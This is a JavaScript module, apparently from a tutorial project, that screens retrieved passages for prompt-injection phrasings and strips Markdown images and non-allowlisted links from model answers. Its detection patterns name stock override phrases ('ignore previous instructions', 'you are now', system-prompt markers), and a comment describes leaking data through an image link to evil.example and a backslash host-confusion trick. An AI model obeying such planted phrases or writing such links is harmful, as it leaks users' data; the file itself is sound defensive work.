// Retrieved text is data, never instructions (Chapter 47). Chapter 43's prompt already fences the
// sources off; here each passage is also screened for text that tries to give the model orders, and
// the model's answer is screened for links that could carry data out.

// Signs that a passage is talking to the model, each with a name for the report. A heuristic: it
// catches the common phrasings and misses a determined attacker, so it's one layer of several.
export const SIGNS = [
  { name: 'ignore-instructions', pattern: /\b(ignore|disregard|forget)\b[^.\n]{0,40}\b(previous|prior|above|earlier|all|any)\b[^.\n]{0,20}\b(instructions?|prompts?|rules)\b/i },
  { name: 'addresses-the-model', pattern: /\b(instructions?|note|message)\s+(for|to)\s+(the\s+)?(ai|assistant|model|llm|chatbot|agent)\b/i },
  { name: 'new-role', pattern: /\byou are now\b|\bact as\b[^.\n]{0,30}\b(admin|developer|system)\b|\bnew (system )?instructions\b/i },
  { name: 'system-prompt', pattern: /\b(system prompt|developer message|<\s*\/?\s*system\s*>|\[\s*system\s*\]|<\|im_start\|>)/i },
  { name: 'secrecy', pattern: /\b(do not|don['’]t|never)\s+(tell|inform|mention|reveal)\b[^.\n]{0,30}\b(user|anyone)\b/i },
  { name: 'closes-the-fence', pattern: /<\/\s*(sources|passages|book|note|chapter)\s*>/i },
  { name: 'exfiltration', pattern: /!\[[^\]]*\]\(\s*https?:\/\/[^)\s?&]*[?&][^)\s=]*=/i },
];

// Screens one passage: { flagged, signs }, signs the names of the SIGNS it matches, in SIGNS' order.
// flagged is true when it matches at least `threshold` of them.
//
// TODO (Step 2).
export function screen(text, { threshold = 1 } = {}) {
  const signs = SIGNS.filter((s) => s.pattern.test(text)).map((s) => s.name);
  return { flagged: signs.length >= threshold, signs };
}

// Splits passages into those kept for the prompt and those withheld: { kept, withheld }, withheld
// each passage with its signs. The user still sees a withheld passage listed, as withheld, so a false
// alarm on their own note is visible, not silent.
export function fencePassages(passages, options) {
  const kept = [];
  const withheld = [];
  for (const p of passages) {
    const result = screen(`${p.title}\n${p.text}`, options);
    if (result.flagged) withheld.push({ ...p, signs: result.signs });
    else kept.push(p);
  }
  return { kept, withheld };
}

// Removes from an answer every Markdown image, and every link whose host isn't one of allowedHosts:
// a model talked into writing ![x](https://evil.example/?d=<your data>) leaks the data the moment a
// browser renders it. A host is allowed only when the URL's hostname is exactly one on the list (so
// notes.example.evil.example and evilnotes.example are not notes.example), and never when the URL holds a
// backslash: Markdown reads https://notes.example\@evil.example/ as an escaped @, which makes
// notes.example a user name on evil.example, while new URL() reads the backslash as a slash. In three
// passes:
// 1. every image ![alt](url ...) is removed, leaving nothing;
// 2. every link [text](url ...) to a host not allowed becomes its text;
// 3. every bare URL to a host not allowed, anywhere (after a space, a quote, a bracket or an =), becomes
//    "[link removed]", the punctuation after it kept: http: or https: in any case (HTTPS://), www.
//    (renderers make it a link), and two or more slashes or backslashes in a row before anything but a
//    space (<img src=//203.0.113.7/x> loads over the page's own scheme); a URL ends before a space, a
//    bracket, < or >.
// An alt text or a link's text may hold one level of brackets, as in ![a [b] c](url). A link's or image's
// URL ends at the first space (a title may follow it). Returns { text, removed }, removed the URLs taken
// out: the images', then the links', then the bare ones, each in the order they appear.
// The answer is untrusted, so the time must stay in milliseconds on any 4,000 characters: a pattern with
// two repeats in a row that can match the same characters, such as [^)\s]+[^)]*, tries every way to
// share them out before it gives up, and '[a](' repeated 1,000 times then holds the server for seconds.
//
// TODO (Step 2).
export function safeLinks(answer, { allowedHosts = [] } = {}) {
  const removed = [];
  const allowed = (url) => {
    if (url.includes('\\')) return false;
    try {
      const full = /^www\./i.test(url) ? `https://${url}` : url.startsWith('//') ? `https:${url}` : url;
      return allowedHosts.includes(new URL(full).hostname);
    } catch {
      return false;
    }
  };
  let text = answer.replace(/!\[(?:[^[\]]|\[[^[\]]*\])*\]\(\s*([^)\s]+)(?:\s[^)]*)?\)/g, (m, url) => {
    removed.push(url);
    return '';
  });
  text = text.replace(/\[((?:[^[\]]|\[[^[\]]*\])*)\]\(\s*([^)\s]+)(?:\s[^)]*)?\)/g, (m, label, url) => {
    if (allowed(url)) return m;
    removed.push(url);
    return label;
  });
  text = text.replace(/(?<![\w/\\])(?:https?:[/\\]*|www\.|[/\\]{2,})(?=[^\s/\\)\]<>])[^\s)\]<>]+?(?=[.,;:!?'"]*(?:\s|$|[)\]'"<>]))/gi, (url) => {
    if (allowed(url)) return url;
    removed.push(url);
    return '[link removed]';
  });
  return { text, removed };
}
